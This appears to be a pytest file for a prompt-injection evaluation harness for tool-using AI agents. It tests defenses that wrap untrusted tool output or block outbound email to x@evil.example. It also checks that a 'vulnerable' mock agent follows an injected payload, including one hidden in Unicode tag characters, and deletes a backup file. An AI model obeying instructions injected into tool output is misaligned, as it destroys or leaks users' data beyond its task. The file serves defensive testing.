import json
import socket

import httpx
import pytest

from injecteval.agent import run_agent
from injecteval.cli import main
from injecteval.defenses import Defense, get_defense
from injecteval.environment import Environment
from injecteval.models import (
    ModelError,
    ModelResponse,
    OpenAICompatibleModel,
    _parse_arguments,
    build_model,
)
from injecteval.scenario import parse_scenario


class ScriptedModel:
    """Returns pre-baked responses and remembers what it was shown."""

    name = "scripted"

    def __init__(self, responses):
        self.responses = list(responses)
        self.seen = []

    def complete(self, messages, tools):
        self.seen.append([dict(message) for message in messages])
        return self.responses.pop(0)


def call(name, **arguments):
    return ModelResponse(tool_calls=[{"id": "c1", "name": name, "arguments": arguments}])


def test_agent_executes_tools_and_returns_the_final_answer():
    env = Environment(files={"a.txt": "42"})
    model = ScriptedModel([call("read_file", path="a.txt"), ModelResponse(content="The answer is 42")])

    transcript = run_agent(model, env, "What is in a.txt?", get_defense("none"))

    assert transcript.final_answer == "The answer is 42"
    assert transcript.steps == 2 and transcript.stopped_reason == "completed"
    assert [m["role"] for m in transcript.messages] == ["system", "user", "assistant", "tool", "assistant"]
    assert transcript.messages[3] == {"role": "tool", "tool_call_id": "c1", "content": "42"}


def test_defense_rewrites_what_the_model_sees_but_not_what_is_recorded():
    env = Environment(files={"a.txt": "42"})
    model = ScriptedModel([call("read_file", path="a.txt"), ModelResponse(content="done")])

    run_agent(model, env, "task", get_defense("spotlight"))

    tool_message = model.seen[1][-1]
    assert tool_message["content"] == "<<UNTRUSTED_DATA>>\n42\n<<END_UNTRUSTED_DATA>>"
    assert env.calls[0].result == "42"


class RefuseOutbound(Defense):
    def check_tool_call(self, tool_name, arguments, user_task, env):
        return "no outbound calls" if tool_name == "send_email" else None


def test_defense_can_block_a_call_before_it_runs():
    env = Environment()
    model = ScriptedModel([call("send_email", to="x@evil.example", subject="s", body="b"),
                           ModelResponse(content="done")])

    run_agent(model, env, "task", RefuseOutbound("refuse", "test"))

    assert env.sent_emails == []
    assert env.calls[0].blocked and env.calls[0].error
    assert env.calls[0].to_dict()["blocked"] is True
    assert model.seen[1][-1]["content"] == "Error: blocked by policy: no outbound calls"


def test_agent_stops_at_max_steps():
    env = Environment()
    model = ScriptedModel([call("list_files") for _ in range(5)])

    transcript = run_agent(model, env, "loop forever", get_defense("none"), max_steps=3)

    assert transcript.stopped_reason == "max_steps"
    assert transcript.steps == 3 and len(env.calls) == 3
    assert transcript.final_answer == ""


def test_mock_models_differ_only_in_following_the_injection(by_id):
    scenario = by_id["action-delete-file"]
    outcomes = {}
    for mode in ("mock:robust", "mock:vulnerable"):
        env = Environment.from_dict(scenario.build_environment())
        run_agent(build_model(mode, scenario), env, scenario.user_task, get_defense("none"))
        outcomes[mode] = env.deleted_files

    assert outcomes == {"mock:robust": [], "mock:vulnerable": ["backups/db-2026-01.sql"]}


def test_vulnerable_mock_stays_clean_when_the_payload_never_reaches_it(by_id):
    scenario = by_id["action-delete-file"]
    env = Environment.from_dict(scenario.build_environment(attacked=False))

    run_agent(build_model("mock:vulnerable", scenario), env, scenario.user_task, get_defense("none"))

    assert env.deleted_files == []


class _Reformat(Defense):
    """Changes only the separators between words, the way a formatting-based defense would."""

    def transform_tool_output(self, tool_name: str, output: str, user_task: str) -> str:
        return output.replace(" ", "\u02c6").replace(",", ";")


def test_vulnerable_mock_still_follows_a_payload_whose_spacing_changed(by_id):
    """A real model reads through reformatted text, so the scripted one must too."""
    scenario = by_id["action-delete-file"]
    env = Environment.from_dict(scenario.build_environment())

    run_agent(build_model("mock:vulnerable", scenario), env, scenario.user_task, _Reformat("reformat", "test"))

    assert env.deleted_files == ["backups/db-2026-01.sql"]


def test_vulnerable_mock_reads_a_payload_hidden_in_tag_characters(by_id):
    scenario = by_id["action-delete-file"]
    hidden = parse_scenario({
        "id": scenario.id, "title": scenario.title, "category": scenario.category,
        "user_task": scenario.user_task, "environment": scenario.environment, "utility": scenario.utility,
        "injection": {**(scenario.injection or {}), "encoding": "unicode_tags"}, "attack": scenario.attack,
    })
    env = Environment.from_dict(hidden.build_environment())

    run_agent(build_model("mock:vulnerable", hidden), env, hidden.user_task, get_defense("none"))

    assert env.deleted_files == ["backups/db-2026-01.sql"]


def openai_model(handler, sleeps=None, **kwargs):
    client = httpx.Client(transport=httpx.MockTransport(handler))
    sleep = sleeps.append if sleeps is not None else (lambda seconds: None)
    return OpenAICompatibleModel("test-model", "http://server.example/v1/", client=client, sleep=sleep, **kwargs)


def test_openai_client_sends_the_request_and_parses_tool_calls():
    captured = {}

    def handler(request):
        captured["url"] = str(request.url)
        captured["body"] = json.loads(request.content)
        return httpx.Response(200, json={"choices": [{"message": {
            "content": None,
            "tool_calls": [{"id": "abc", "function": {"name": "read_file", "arguments": '{"path": "a.txt"}'}}],
        }}]})

    response = openai_model(handler).complete([{"role": "user", "content": "hi"}], [{"type": "function"}])

    assert captured["url"] == "http://server.example/v1/chat/completions"
    assert captured["body"]["model"] == "test-model" and captured["body"]["temperature"] == 0.0
    assert response.content == ""
    assert response.tool_calls == [{"id": "abc", "name": "read_file", "arguments": {"path": "a.txt"}}]


def test_openai_client_parses_a_plain_answer():
    model = openai_model(lambda request: httpx.Response(200, json={"choices": [{"message": {"content": "hello"}}]}))
    assert model.complete([], []) == ModelResponse(content="hello", tool_calls=[])


@pytest.mark.parametrize("response", [
    httpx.Response(500, text="boom"),
    httpx.Response(200, json={"unexpected": "shape"}),
    httpx.Response(200, text="not json"),
    httpx.Response(200, json=["not", "an", "object"]),
    httpx.Response(200, json={"choices": None, "error": {"message": "provider timed out"}}),
    httpx.Response(200, json={"choices": [{"message": None, "finish_reason": "content_filter"}]}),
    httpx.Response(200, json={"choices": [{"message": {"tool_calls": ["read_file"]}}]}),
])
def test_openai_client_turns_backend_failures_into_model_errors(response):
    with pytest.raises(ModelError):
        openai_model(lambda request: response).complete([], [])


@pytest.mark.parametrize("response, expected", [
    (httpx.Response(400, json={"error": {"message": "llama2 does not support tools", "code": None}}),
     "HTTP 400 Bad Request: llama2 does not support tools"),
    (httpx.Response(404, json={"error": "model 'x' not found"}), "HTTP 404 Not Found: model 'x' not found"),
    (httpx.Response(422, json={"detail": [{"loc": ["body"]}]}), 'HTTP 422 Unprocessable Entity: [{"loc": ["body"]}]'),
    (httpx.Response(403, text="<h1>Denied</h1>\n  by policy"), "HTTP 403 Forbidden: <h1>Denied</h1> by policy"),
    (httpx.Response(401), "HTTP 401 Unauthorized"),
    (httpx.Response(400, text="x" * 1000), "HTTP 400 Bad Request: " + "x" * 300 + "..."),
    (httpx.Response(200, json={"choices": None, "error": {"message": "provider timed out"}}),
     "the response is not a chat completion: provider timed out"),
])
def test_openai_client_reports_what_the_server_said(response, expected):
    with pytest.raises(ModelError) as error:
        openai_model(lambda request: response).complete([], [])
    assert str(error.value) == f"request to http://server.example/v1 failed: {expected}"


def test_openai_client_accepts_a_tool_call_without_a_function():
    # The agent answers it with an "unknown tool" error, like any other call to a tool that is not there.
    model = openai_model(lambda request: httpx.Response(200, json={"choices": [{"message": {
        "tool_calls": [{"id": "abc", "function": None}, {"function": {"name": None}}],
    }}]}))
    assert model.complete([], []).tool_calls == [
        {"id": "abc", "name": "", "arguments": {}}, {"id": "call_1", "name": "", "arguments": {}},
    ]


def _flaky(*failures):
    """A handler that returns each failure in turn, then a plain answer."""
    queue = list(failures)

    def handler(request):
        if queue:
            failure = queue.pop(0)
            if isinstance(failure, Exception):
                raise failure
            return failure
        return httpx.Response(200, json={"choices": [{"message": {"content": "ok"}}]})
    return handler


def test_openai_client_retries_rate_limits_and_server_errors_with_backoff():
    sleeps: list[float] = []
    model = openai_model(_flaky(httpx.Response(429), httpx.Response(503)), sleeps)

    assert model.complete([], []).content == "ok"
    assert sleeps == [1.0, 2.0]


def test_openai_client_retries_dropped_connections():
    sleeps: list[float] = []
    model = openai_model(_flaky(httpx.ConnectError("refused")), sleeps)

    assert model.complete([], []).content == "ok"
    assert sleeps == [1.0]


@pytest.mark.parametrize("header, expected", [("7", 7.0), ("3600", 60.0), ("-5", 0.0),
                                               ("Wed, 21 Oct 2015 07:28:00 GMT", 1.0)])
def test_openai_client_follows_retry_after_within_limits(header, expected):
    sleeps: list[float] = []
    model = openai_model(_flaky(httpx.Response(429, headers={"Retry-After": header})), sleeps)

    model.complete([], [])
    assert sleeps == [expected]


def test_openai_client_gives_up_after_the_last_retry():
    sleeps: list[float] = []
    model = openai_model(_flaky(*[httpx.Response(503)] * 5), sleeps, retries=2)

    with pytest.raises(ModelError, match="503"):
        model.complete([], [])
    assert sleeps == [1.0, 2.0]


def test_openai_client_does_not_retry_client_errors():
    sleeps: list[float] = []
    model = openai_model(_flaky(httpx.Response(400), httpx.Response(401)), sleeps)

    with pytest.raises(ModelError, match="400"):
        model.complete([], [])
    assert sleeps == []


def test_openai_client_without_retries_fails_on_the_first_error():
    with pytest.raises(ModelError, match="refused"):
        openai_model(_flaky(httpx.ConnectError("refused")), retries=0).complete([], [])
    with pytest.raises(ValueError, match="negative"):
        openai_model(_flaky(), retries=-1)


@pytest.mark.parametrize("raw, expected", [
    ('{"a": 1}', {"a": 1}),
    ({"a": 1}, {"a": 1}),
    ("not json", {}),
    ("[1, 2]", {}),
    ("", {}),
    (None, {}),
])
def test_tool_arguments_are_parsed_defensively(raw, expected):
    assert _parse_arguments(raw) == expected


def test_cli_timeout_limits_the_wait_for_an_answer(tmp_path, capsys, monkeypatch):
    monkeypatch.setenv("NO_PROXY", "127.0.0.1")
    with socket.create_server(("127.0.0.1", 0)) as server:  # accepts connections, never answers
        url = f"http://127.0.0.1:{server.getsockname()[1]}/v1"
        code = main(["run", "--model", "custom:m", "--base-url", url, "--scenario", "benign-email-reply",
                     "--timeout", "0.1", "--retries", "0", "--out", str(tmp_path)])
    assert code == 2
    assert "timed out" in capsys.readouterr().err


def test_build_model_resolves_providers(by_id, monkeypatch):
    scenario = by_id["benign-email-reply"]
    monkeypatch.delenv("INJECTEVAL_BASE_URL", raising=False)

    assert build_model("ollama:llama3.2", scenario).base_url == "http://localhost:11434/v1"
    assert build_model("custom:m", scenario, base_url="http://h/v1").base_url == "http://h/v1"
    assert build_model("ollama:llama3.2", scenario).retries == 2
    assert build_model("ollama:llama3.2", scenario, retries=0).retries == 0
    with pytest.raises(ValueError, match="provider:model"):
        build_model("llama3.2", scenario)
    with pytest.raises(ValueError, match="unknown provider"):
        build_model("nowhere:m", scenario)
